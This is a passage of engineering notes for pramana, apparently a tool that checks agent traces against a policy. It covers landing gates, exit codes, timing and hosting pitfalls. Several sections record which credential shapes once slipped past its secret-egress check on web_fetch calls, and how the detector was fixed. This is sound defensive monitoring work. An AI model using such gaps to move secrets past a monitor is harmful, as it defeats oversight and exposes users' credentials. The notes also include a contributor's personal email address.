person is not a gate. `scripts/land.py` is the gate: it runs `scripts/check_all.py --verdicts`, reads one line per guard
that did not pass (`<verb> <name>  <detail>`, the name being everything between the verb and the double space), and
refuses with the names it refused on.

- the deferrals live in `scripts/land_skip.json`, each an exact guard name and the reason it cannot pass before a commit
  exists; an entry naming a guard that is not in the tree is a refusal, so a waiver cannot outlive what it excuses.
  pramana's list is empty, because the runner already names the six guards it does not run.
- a line the gate cannot read a name from is blocking, never deferred.
- `--full` also runs the two guards that need node with node hidden from PATH, and each must exit 3. A guard that passes
  with its tool absent measured nothing.

The push is `/workspace/push-pramana.sh`, outside the tree: it commits, stamps, commits the stamp and pushes, reading the
remote URL from the standing clone so no credential is in the repository or in `land.json`.

Proved in three steps rather than assumed: `--dry-run` passes and says which environment it ran in; a planted failing
`TestCase` makes it exit 1 with `REFUSED: 2 guard(s) failed: recorded test count, the test suite`; and
`scripts/land_selftest.py --full` plants both faults itself - the red suite and a browser guard that reports a pass with
node hidden - and requires each to be caught, exit 0. The planted test is a `unittest.TestCase`, not a bare function: this
lane's suite collects classes, and the first version of the selftest planted a function that ran nothing and read as a
pass.

## Known deviations in the record

Facts about this repository that are wrong in a way nothing here will fix, kept so a later sweep sees them as known
rather than discovering them:

- **`v1.0.0`'s tagger name is `Samrudh2006`**, his GitHub handle, rather than his full name. The tagger email is his
  (`samrudhdwivedula12@gmail.com`), so the credit is right and the tag is left alone: rewriting a pushed tag costs more
  than the inconsistency. Every other tag - 12 of the 13 - carries the full name.
- **`16b98e2` is red on the timing job**, for a fault fixed in the next commit. Its workflow read the load gate's exit
  code in a `bash -e` step, so a busy runner's 75 became a failure; `b1b59c8` fixes the step and adds gate 18. The commit
  is left as it is: a pushed main is not rewritten to turn a red check green.
- **`99975cd` carries work under a stamp message.** `commit.py` refused the real commit (nothing was staged), the stamp
  step refused too, and the next command committed the staged tree under "build: name commit 7c5ed59". The content is
  right and every gate passed on it; the message is wrong and the stamp it names was stale, corrected on top in
  `38e214a`. The history is not rewritten: a pushed main is not rewritten for a message. The rule that would have
  caught it is in `commit.py` now - a stamp message over anything but the stamp files is refused.

## Exit codes: 0 verified, 1 wrong, 2 argparse, 3 cannot decide

- **0** the question was asked and the answer is good.
- **1** the thing is wrong, and the message names what.
- **2** usage error: a bad flag, a bad path argument, a missing argument - what argparse returns, and
  nothing else. A script that invents 2 for "could not read" collides with the one code every caller
  already reads as "I invoked this wrong".
- **3** cannot decide: the question could not be asked - node not installed, a ref absent from the
  clone, a shallow history, no identity configured and nothing staged.

`check_all` inherits the code rather than flattening it: **1** when any gate failed (a known fault
outranks an unknown one), **3** when none failed but one could not decide, **0** only when every gate
decided and agreed. It names the undecided gates, and it writes the mark a commit requires only on 0.
A caller that retries tests 3 specifically, not "anything that is not 0 or 1".

This was the third place in one day the same distinction had to be made - the guard, the caller, the
aggregate - which is why it lives here beside the four codes rather than in anyone's head.

The consequence is deliberate: an undecided gate writes no mark, so a commit cannot be made from a
tree where a gate could not answer. In a shallow clone that means `git fetch --unshallow` before
committing, rather than a green that means "I did not look".

Corrected here 2026-12-31: `check_hero_script.py` returned 2 for a missing node and
`ab_verify.py` returned 2 for a ref it could not read - both cannot-decide, both now 3 - and
`stamp_build.py` returned 2 for a tree holding changes that are not the stamp, which is a wrong tree
rather than a wrong invocation, now 1. The path-argument cases keep 2, which the table allows.

## The git a guard starts is quiet too

Found 2027-01-01, handed over from soc-suite (`7f93b0f`): an index pack started in the middle of a
commit and the commit looked hung for as long as it took. `gc.auto` and `maintenance.auto` are set
in the environment the landing runs in, and the clone's config carries the same two as a backstop,
so a git somebody starts by hand is quiet as well.

The first version of the rule was per call site, and that is the version that decays: the next guard
that starts git forgets it. So the settings live in `scripts/quiet_git.py`, `quiet_git.install()`
puts them in the process environment, and every child inherits them. `check_all.py`, `commit.py`,
`land.py` and `stamp_build.py` install it; the push command exports the same two variables so the
shell around them is covered too.

The test that holds it asks a repository `install()` never touched, because reading the clone it did
write passes on the backstop alone: the first version of that test passed with the environment update
deleted. With the update deleted it now fails, `'' != '0'`.

## The credential list is a claim about every provider

Found 2027-01-01 by sending one credential of each shape through `web_fetch` against the strict
example policy and reading what came back. Five shapes travelled outbound with no finding at all: a
SendGrid key, a Twilio API key, a Google OAuth client secret, a Slack app-level token, and an AWS
secret access key written beside its name. The tool's own sentence - a secret-shaped string in an
egress call is critical - was false for each of them, and nothing about the run looked wrong.

Two of the five were a second fault underneath the first: the AWS key has no prefix to match, so its
branch matches the name beside it, and the token gate that decides whether to run the patterns at all
compared case-sensitively. `AWS_SECRET_ACCESS_KEY=` is how a .env file writes it, and the gate
refused to run a branch that would have matched. The gate now compares the tokens against a
lowercased copy as well, which is the fix that does not depend on enumerating casings.

The lesson is the one this file keeps relearning: the list was checked where it was written, against
the shapes somebody had in mind. It was never checked the way a stranger sends one.

## A waiver is keyed by its row, not by its figure

The README-figure guard declared six figures that belong only in the README, and keyed each
declaration by the figure itself. Every re-measurement rewrote those six numbers, so every landing
that moved a number also had to edit the waiver before the guard would pass - twice in one
afternoon. A guard that fails on correct work is one people switch off within a week, which is the
failure this guard was built to avoid in the first place.

The key is now the row's label, the words after the bolded figure, which do not move. Both properties
that keep the list honest are held by a test: a waiver survives its figure moving, and every declared
key is a label rather than a figure. A declared row that IS on the page is still refused, so a waiver
still cannot outlive its reason.

## The second sweep found fifteen more

The first sweep fixed five credential shapes and left the list looking complete. The second sweep, run
the same way an hour later, found fifteen more that travelled outbound with no finding: a Telegram bot
token, a Discord bot token, a Mailgun key, a Shopify admin token, a Notion integration secret, a
Linear API key, a Groq key, a Perplexity key, a Replicate token, a Datadog API key, a Cloudflare API
token, an Azure storage account key, an Atlassian API token, a Square access token and a Vercel token.

Two of those were also a sample error on the way in - a Notion secret is 43 characters after the
prefix and a Linear key 40 - and a sample one character short reads exactly like a pattern that does
not match. Both are fixed by sending the shape the provider issues, which is the only way this list
gets tested.

The false-positive side is what makes a list this long safe: the generated corpus is 100,000 ordinary
traces, and a branch that fires on one of them fails the measurement rather than shipping. Each
branch also carries a token in SECRET_TOKENS, because a branch with no token never runs.

## The gate costs what the list costs, until it does not

Adding fifteen credential shapes to the list took the check pass from 35.5 ms to 47.6 ms per 20,000
events, measured on 2027-01-01 with the same method minutes apart. The cause was the gate: it scanned
the argument string once per token, so the price of the list grew with the list, and the next fifteen
shapes would have cost more again. Instrumenting `secret_shaped` inside a real run put it at 38% of
verify time over 36,708 calls.

The fix is structural rather than a shorter list. Each branch now carries its own tokens, so a call
carrying a Datadog key never runs the Shopify pattern, and a single cheap prefilter in front of them
decides whether any branch is worth trying: every credential in the list is a run of twelve or more
characters from `[A-Za-z0-9_+/=-]`, or it carries a connection string's `@` or a private key's
`BEGIN`. Of 18,465 argument strings in the generated corpus, none carries such a run, so on ordinary
traffic the branches are never reached. `secret_shaped` fell from 38% of verify to 10%, and the check
pass came back to 34.3 ms per 20,000 events with twenty-one more shapes in the list than the 35.5 ms
figure carried.

Family prefixes were deliberately not merged into one loose token. A token broad enough to cover four
vendors is broad enough to fire where it should not, and a false positive is what gets a check
switched off; the structure that costs a little more and cannot misfire is the one to keep.

### Two ways this measurement went wrong on the way

Both looked convincing for a while, and the next person to touch a timing here will meet them.

- **An A/B on the command line read 1.3%.** Running `pramana verify` against two versions and
  comparing wall clock measures interpreter start and parsing, which dominate a short trace: a real
  12 ms difference in the check pass arrived as 0.9 ms. The measurement that decides anything is the
  one `measure.py` takes, over events already in memory.
- **Three end-to-end reads of 222, 223 and 190 ms were the box, not the code.** The load average at
  the time was 0.3 to 0.5 on one core, and the same tree measured 179 ms once the machine was quiet.
  A figure taken under load is a figure about the machine; `measure.py` refuses above 0.30, and the
  refusal is the point rather than an obstacle.

### A pipe reports the exit status of the last command, not the one you asked about

Found 2027-01-01 by raising a false alarm on this tool. `verify` over a folder holding one readable
file and two unreadable ones prints "partial evidence", and the run was read as exit 0: a partial
read reporting success, which is the failure this file exists to prevent. It was not. The command was
`... | head -8`, and `$?` was `head`'s status. Run without the pipe the same command exits 3, and
with `--allow-parse-errors` exits 0, exactly as documented.

The trap belongs here rather than in a transcript because every check written against a piped command
has it: `| head`, `| jq`, `| tee` all return their own status. A guard that reads `$?` through a pipe
is a guard that agrees with itself.

### What this pass checked and found nothing in

Recorded so the next person does not repeat it and so a later regression has a baseline.

- Baseline semantics: a baseline is a multiset of `(check, agent, tool, detail)` counts, not
  positions. One denied shell call in the baseline leaves a second denied call as new (exit 1), a
  different denied command counts as unchanged, and a different violation is new. A baseline from
  another policy is refused by digest.
- Partial evidence: a folder with unreadable files exits 3, and 0 only with `--allow-parse-errors`.
  `evidence.complete` is false and `parse_errors` names them.
- Write failures: `--report` and `--out` aimed at a directory or a read-only path exit 2 with the
  reason, and a file that is not a report is refused by name rather than exported as an empty one.
- `export` with zero findings writes a valid SARIF log with zero results and exit 0.

## A branch can be perfect and never reached

The prefilter in front of the credential branches is a second place a key can be lost: the branch can
match a credential exactly and never run, and the run then reports nothing with no symptom. The
hand-written shape list was the wrong guard for that, because it tests the shapes somebody thought of
- and it was written by the same person who wrote the branches.

The test expands every branch from its own pattern to the shortest string that pattern matches, and
asserts the gate admits it. A branch whose token does not appear in what it matches fails there:
planted one (`gskx_` as the token for the Groq branch), and it names the pattern and the string.
Thirty-seven branches are expanded and checked; the connection-string branch is the one whose classes
are negated, where an expansion is a guess rather than the shape, so it is covered by its own case in
the shape list instead.

## The shell reader paid twice for the same tokens

Found 2027-01-01 by profiling the shell path, which is the expensive one: 306 ms per 20,000 shell
commands against 32.6 ms for the same number of ordinary events. Two costs, both structural rather
than algorithmic.

The write reader and the read reader both need the command's tokens with heredoc bodies removed, so
the strip ran twice per command. It is a pure function of the token list, so it is cached on the tuple
with a bound of 1,024 entries: a retry storm, which is the case where commands repeat inside one
trace, costs nothing the second time, and a trace of unique commands pays a hash and a tuple.

The other was nine patterns passed to `re.match`, `re.finditer`, `re.sub` and `re.split` at the call
site, which is a cache lookup per call - 9,934 of them over 2,000 shell commands. They are compiled
once at module level now.

Alternating A/B on the same traces, five runs each, twice: shell 312.4/313.6 -> 273.4/272.5 ms, a
12.8% cut; ordinary traces 35.6/33.1 -> 32.3/32.9 ms. No behaviour changed: the same 504 tests, the
same corpus results, the same report hashes.

## A check that reads the repository cannot see a hosting rule

Found on a sibling page, 2027-01-01: GitHub Pages runs Jekyll, and Jekyll excludes every path with a
segment starting with an underscore. That page fetched `data/index/_techniques.json` - committed,
present, hashed in the build record - and the served site answered 404. Every check on the tree
passed, and the control was broken for as long as anyone believed it worked.

pramana fetches nothing with an underscore today, so nothing is broken here. Two things changed
anyway, because the shape of the fault is a class rather than an incident:

- `.nojekyll` at the repository root, so a file named `_something.json` is served if one is ever added.
- `scripts/check_served_files.py` reads the page's own fetch targets and asks the server for each
  one, printing the status. It reads five sources - `fetch` calls, `loadJson` helper calls, `path:`
  literals, `data-` attributes on the page, and the document's own loads - and prints every one with
  its count on the first line, so a source that goes to zero is visible instead of silent. A path
  whose name is computed at runtime goes in `EXTRA_PATHS`, which is empty and says what it is for.
  It is deliberately not a `check_all` gate: it needs the network, and a gate that fails when the
  network is down teaches people to skip the gate. It exits 3 when it cannot decide, and it runs
  from the lane after every push, where the deployed state is the question.

"The page works" and "the file is served" are different facts. The build record proves the file is in
the tree; the reader check proves the page renders; only a fetch from the deployed URL proves the
server hands it over.

## A script-only commit could not be pushed at all

Found 2027-01-01 while landing a guard change. The push command stages the page, runs the gate, makes
a stamp commit and pushes. A commit that changed only files the site does not serve - a guard, a test -
leaves the stamp with nothing to write, because the stamp names the newest commit that changed a
published file and that commit is unchanged. `commit.py` refuses an empty commit, the script runs
under `set -e`, and the push never happened. Twice in one hour, with the commit sitting locally and
the report already sent.

The stamp step now treats "nothing staged" as "the stamp is already current" and carries on to the
push; anything else still stops it.

### The shape that removes the stamp hole rather than handling it

The stopgap above branches on an empty stamp. The branch exists only because the stamp is a separate
commit, and a lane whose landing path has no stamp at all cannot have the fault. Three shapes, in
order of how much they remove:

1. **Carry the record in the change's own commit**, naming the parent. A commit cannot contain its own
   sha, so the record would always name the commit before it - which is what the field already means,
   and what the in-flight allowance in `check_asset_version.py` already tolerates. The stamp commit
   disappears, and with it the empty-commit branch.
2. **Drop the stamp commit and read the remote back after the push**, building the landing report from
   that read: `git ls-remote origin HEAD` compared with the sha just made, exit 1 when they differ.
   Nothing can then report a sha that never reached origin, because the report is built from origin.
   This is the shape a sibling lane uses, and it is the one that survives somebody editing the landing
   path later.
3. **What is here now**: treat "nothing staged" as "the stamp is current" and carry on. It works, and
   it is a branch that handles a fault instead of removing it.

Also worth copying from that lane: refusing an empty staged set before anything is committed, with its
own exit code, so the failure reads "nothing was attempted" rather than "something was attempted and
skipped".

## A long test night that dies with "Too many links"

If a test run fails with `mkdir: cannot create directory '/tmp/.tools': Too many links`, or any
`mkdtemp` failure in the same shape, that is /tmp exhaustion and not the change under test: enough
directories were created and never removed that the next command cannot start. The suite avoids it
by making one temporary root per run (`_RUN_ROOT`) and one numbered directory per case under it,
removed once at the end by `atexit` - so a case that calls `tempfile.mkdtemp()` directly is the
thing to fix, not the machine.

## The landing path

`python3 scripts/land.py "<message>" <paths...>` is this repository's landing path. Its last step
runs the push command named in `scripts/land.json`, and that command is this repository's own
`scripts/push.sh` - a byte-identical copy of the fleet's landing script, whose canonical record
lives in soc-suite at `tools/push.sh`. `scripts/check_push_copy.py` hashes the copy against the
constant in that guard, so a copy that drifts is a red by name, and a clone can land itself with
nothing outside its own tree. Before 2027-01-02 the path named a wrapper outside the repository
that no longer existed, so a landing gated, committed and then died at the push step.
